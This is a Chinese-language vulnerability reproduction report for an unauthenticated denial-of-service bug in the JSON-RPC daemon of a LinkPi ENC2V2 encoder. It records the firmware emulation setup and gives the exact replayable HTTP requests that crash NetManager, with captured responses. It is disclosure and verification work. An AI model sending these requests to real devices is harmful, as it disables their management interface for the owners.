# VULN-jsonrpc-null-deref-dos —— LinkPi ENC2V2 20260930 JSON-RPC daemon 空指针解引用（`/RPC2` 未认证请求未知对象 → NetManager SIGSEGV，管理面 DoS）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC2V2（HiSilicon HI3531DV200，ARM aarch64），固件 build **20260930**
  （镜像 digest：`sha256:490373e93957e23356422c653a6ea8b64831947be936c6b73c407e6cb9bdad9e`）
- 组件：`/link/bin/NetManager`（aarch64，自研 `JsonRPCServer`，nginx `/RPC2` 反代 127.0.0.1:6002）
- 根因：
  - `NetManager` 的 `JsonRPCServer::call` 在 method 名找不到已注册对象/方法的分支返回/写入 NULL，随后对结果指针解引用 → SIGSEGV。
  - nginx `/RPC2` 暴露在 80 端口且不做鉴权；任何未认证客户端可触发。
- 触发：未认证 `POST /RPC2`，JSON-RPC method 的对象前缀是未注册对象（如 `rpcz_4dc8705c.no_such_method`）→ NetManager 崩溃；之后 `/RPC2` 请求返回 502。
- 可观察现象（实测）：
  - 基线：`POST /RPC2` `net.getState` → 200 `{"result": {"gw": "eth0", ...}}`（daemon 存活、分发正常）。
  - 触发：`POST /RPC2` `rpcz_<rand>.no_such_method` → 502 Bad Gateway（NetManager 已退出）。
  - 验证：再发基线的 `net.getState` → 仍 502（daemon 没有自行恢复）。
- 证据：`evidence/VULN-jsonrpc-null-deref-dos.pcap`（66 帧，sha256 `3a476bdb1a563b41ff2772400f139a7381071118ab4a3866b837631730edf8d6`）、`poc/VULN-jsonrpc-null-deref-dos.py`、本报告
- 估计严重度：7.5（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H）

## 2. 前置条件与边界

- 前置条件：NetManager 正处于运行状态（真机 `init.sh` 第 16 行拉起，`app.sh` 的 `default_programs` 也含它）。
- 本实验容器内：镜像 `entry.sh` 只起 php-fpm 与 nginx，用 docker exec 手工按固件方式启动 NetManager：`. /etc/profile; /qemu-aarch64-static /link/bin/NetManager > /tmp/netmgr.log 2>&1`。
- 与 ENC1 的差异：ENC2V2（HI3531DV200）**没有 `/link/bin/Monitor`**（`app.sh` 的 `mk_mon_monitor` 在该芯片上返回空），`/RPC6`(7020) 无后端（恒 502）。因此本 PoC 改打 **`/RPC2` NetManager**，基线方法用 NetManager 已注册对象 `net` 的 `net.getState`。同一 `JsonRPCServer::call` 空指针路径在 ENC2V2 的 `/RPC3` PortCtrl、`/RPC5` PTZ、`/RPC7` OLED 上也手工复现过可崩，未另立条。
- 不覆盖：其他 RPC 后端（`/RPC`→6001 Encoder、`/RPC4`→6004 mqtt、`/RPC8`→7040 Logger、`/RPC9`→7050）未逐个测；真机守护循环对 NetManager 的自动恢复未实测。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc2v2-20260930.zip`（125,911,228 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/HI3531DV200/rootfs/rootfs-enc2v2-20260930.zip`，
  Last-Modified 2026-10-10；需经代理下载）
  - zip sha256：`29dc37e45b6fea0bd84aebe001e07b7ae2de9227a2b1fa3c0865d1503b10f467`
  - 包内 `rootfs.ext4` 是 **Android sparse ext4 v1.0**（magic 0xed26ff3a，block=4096，total_blks=256000，
    3971 chunks，337,189,440 字节）sha256：`4d03e030521dbd621fe5a2b8547565da842b6415dc95b3f7167f0cc8a32af388`
  - 解包：`python3 tools/sparse_to_raw.py unz/rootfs.ext4 unz/rootfs.raw`（raw 1000 MiB，sha256 `c825a42a3fc455a7af2499e3a0de6a478a78097db42a8338129152e2caeaaa36`）
    → `debugfs -R "rdump / extracted/rootfs" unz/rootfs.raw`（e2fsprogs 1.47.4，
    `/opt/homebrew/opt/e2fsprogs/sbin/debugfs`）；包内另有 `kernel`、`u-boot.bin`、`update.bin` 等，未放进镜像。
  - Web 文件核对：`/link/webflex`（499 个文件）与 ENC1 20260930 逐字节一致（`diff -rq` 无差异）；
    `link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。
    `/usr/nginx/conf` 与 ENC1 逐字节一致。`/link/shell` 与 ENC1 仅 `cron.sh`、`init/chip.sh` 不同
    （及厂商残留 `.swp` 文件名不同）。→ 20 条 VULN 的 Web/脚本层根因原样存在。
- **镜像**：`linkpi-enc2v2:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:490373e93957e23356422c653a6ea8b64831947be936c6b73c407e6cb9bdad9e`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样；**ARM aarch64**（glibc 2.29，`/lib/ld-linux-aarch64.so.1`）。
    宿主机同为 aarch64，但厂商静态二进制是自解包/自重定位启动，在 Apple-silicon 的 Docker VM CPU 上直接执行会
    SIGILL；因此厂商 php-fpm / nginx 都经 `qemu-aarch64-static`（7.2，Debian arm64 `qemu-user-static` 包）运行。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`（PHP 8.0.28，php-fpm 以 root `-R` 运行）；
    `/usr/nginx/sbin/nginx -p /usr/nginx`（nginx **1.22.1** + nginx-http-flv-module **1.2.4**）。
  - `/usr/nginx/sbin/nginx` 是 lab wrapper（`exec /qemu-aarch64-static /usr/nginx/sbin/nginx.bin "$@"`），
    厂商原二进制未改保留为 `nginx.bin`（sha256 `2f747d4e3e2a6ed905db3c5418ca351c2d778e26d8dd312cd5e46650d9a0c038`）。
    原因：php-fpm 在 qemu-user 下的 `exec()` 是宿主 execve，直接跑静态自解包 nginx 会 SIGILL，
    `relay.php root/setLphAuth` 的 `nginx -s reload` 必须经 wrapper 回到 qemu。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，title LinkPi）。
- **与 ENC1 的差异**（迁移对照用）：
  1. 芯片 HI3531DV200（ENC1 为 HI3520DV400），**ARM aarch64**（ENC1 是 ARM32）；
  2. `/link/webflex`（全部 PHP）与 `/usr/nginx/conf` 与 ENC1 逐字节一致 → Web 层 20 条根因原样存在；
  3. **BusyBox v1.30.1**（2020-03-24；ENC1 1.20.2）——`tar` 拒绝 symlink 成员；
  4. PHP 8.0.28（同 ENC1）→ `VULN-lph-login-typejuggling-auth-bypass` 仍可达；
  5. **没有 `/link/bin/Monitor`**（`app.sh` 的 `mk_mon_monitor` 对 HI3531DV200 返回空）→ `/RPC6`(7020) 无后端恒 502。
    `VULN-jsonrpc-null-deref-dos` 改打 **`/RPC2` NetManager**（基线 `net.getState`）实测 PASS；
    `/RPC3` PortCtrl、`/RPC5` PTZ、`/RPC7` OLED 的同一空指针路径也手工复现过可崩，未另立条；
  6. `/link/bin` 集合：Encoder、Logger、NetManager、OLED、PTZ、PortCtrl、Scriptor（缺 libQt5Script.so.5，起不来）、
    gdb、mqtt、rtc、sls、frpc、avahi-daemon、dbus-daemon —— 无 Monitor；
  7. `/etc/group`：`root::0:`，`audio:x:1001:root` → BusyBox `id` 输出
    `uid=0(root) gid=0(root) groups=0(root),1001(audio)`（gid 仍是 0，组名 root）；
  8. `service.json` 同 ENC1：telnet/ssh/php/nginx/crond/onvif/ndi/sls=true，frp/trans=false；
    `hardware.json`：fac=ENC2，model=ENC2V2，chip=HI3531DV200，`gpio.type`=sysfs、`gpio.mux`=`himm 0x010FF0048 0x1000`。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc2v2_20260930 linkpi-enc2v2:20260930
PORT=$(docker port linkpi_enc2v2_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-jsonrpc-null-deref-dos.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-jsonrpc-null-deref-dos \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 6 | `POST /RPC2` | 200 | 3424 |
| 19 | `GET /dashboard.php` | 302 |  |
| 32 | `POST /RPC2` | 502 | 157 |
| 46 | `POST /RPC2` | 502 | 157 |
| 59 | `GET /dashboard.php` | 302 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：基线：`POST /RPC2` 已注册对象 `net` 的 `net.getState` → HTTP 200 JSON-RPC result（NetManager 存活，分发正常）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 67
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-6c1235bc7daad2a583f613b1
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.getState", "params": []}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": {
        "gw": "eth0",
        "interface": {
            "erspan0": {
                "dev": "erspan0",
                "dns": "",
                "gw": "",
                "ip": "",
                "ipv6": [
                ],
                "linkup": false,
      …
```

### 第 2 步：对照：`GET /dashboard.php` → 302（Web UI 有会话门）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-6c1235bc7daad2a583f613b1
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=0e0c13d2f360774a3c3ec9bf9d650f27; path=/
Location: /login.php
```

### 第 3 步：触发：`POST /RPC2` 方法名的对象前缀是未注册对象 → `{<random>.no_such_method}` → 502（`/link/bin/NetManager` 段错误崩溃）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 83
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-6c1235bc7daad2a583f613b1
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "rpcz_4dc8705c.no_such_method", "params": []}
```

**关键响应**：

```http
HTTP/1.1 502 Bad Gateway
Content-Type: text/html

<html>
<head><title>502 Bad Gateway</title></head>
<body>
<center><h1>502 Bad Gateway</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

注：ENC2V2（HI3531DV200）没有 `/link/bin/Monitor`，`/RPC6`(7020) 无后端；本 PoC 改打 `/RPC2` NetManager。未知对象前缀走 `JsonRPCServer::call` 的失败分支，对 NULL 结果指针解引用 → NetManager 退出，nginx 反代随即 502。

### 第 4 步：验证：再发基线的已知方法 → 仍 502（daemon 没有自行恢复）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 67
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-6c1235bc7daad2a583f613b1
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.getState", "params": []}
```

**关键响应**：

```http
HTTP/1.1 502 Bad Gateway
Content-Type: text/html

<html>
<head><title>502 Bad Gateway</title></head>
<body>
<center><h1>502 Bad Gateway</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 5 步：对照：`GET /dashboard.php` → 仍 302（nginx + php-fpm 不受影响）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-6c1235bc7daad2a583f613b1
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=ddf9e2a34a3b84bc12858c6d4e3870ea; path=/
Location: /login.php
```

## 5. 判定依据（证据）

- `evidence/VULN-jsonrpc-null-deref-dos.pcap`：**66 帧**；sha256 `3a476bdb1a563b41ff2772400f139a7381071118ab4a3866b837631730edf8d6`
- nonce：`RV-6c1235bc7daad2a583f613b1`（MANIFEST 同名；PCAP 原始字节出现 **5** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57298`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `baseline: POST /RPC2 net.getState -> HTTP 200 JSON-RPC result (daemon alive): HTTP 200 body[:100]='{\n    "id": 1,\n    "jsonrpc": "2.0",\n    "result": {\n        "gw": "eth0",\n        "interface": {\n  '` |
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `trigger: POST /RPC2 method rpcz_4dc8705c.no_such_method -> backend gone (HTTP 502): HTTP 502 body[:100]='<html>\r\n<head><title>502 Bad Gateway</title></head>\r\n<body>\r\n<center><h1>502 Bad Gateway</h1></cente'` |
| PASS | `verify: repeat net.getState after trigger -> still 502 (daemon crashed): HTTP 502 body[:100]='<html>\r\n<head><title>502 Bad Gateway</title></head>\r\n<body>\r\n<center><h1>502 Bad Gateway</h1></cente'` |
| PASS | `control: GET /dashboard.php after trigger -> still 302 (web tier unaffected): HTTP 302 Location='/login.php'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- PortCtrl/PTZ/OLED 的崩溃面（已手工复现，未做成条目）。
- 真机守护循环下 NetManager 的恢复时间。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-jsonrpc-null-deref-dos.md`
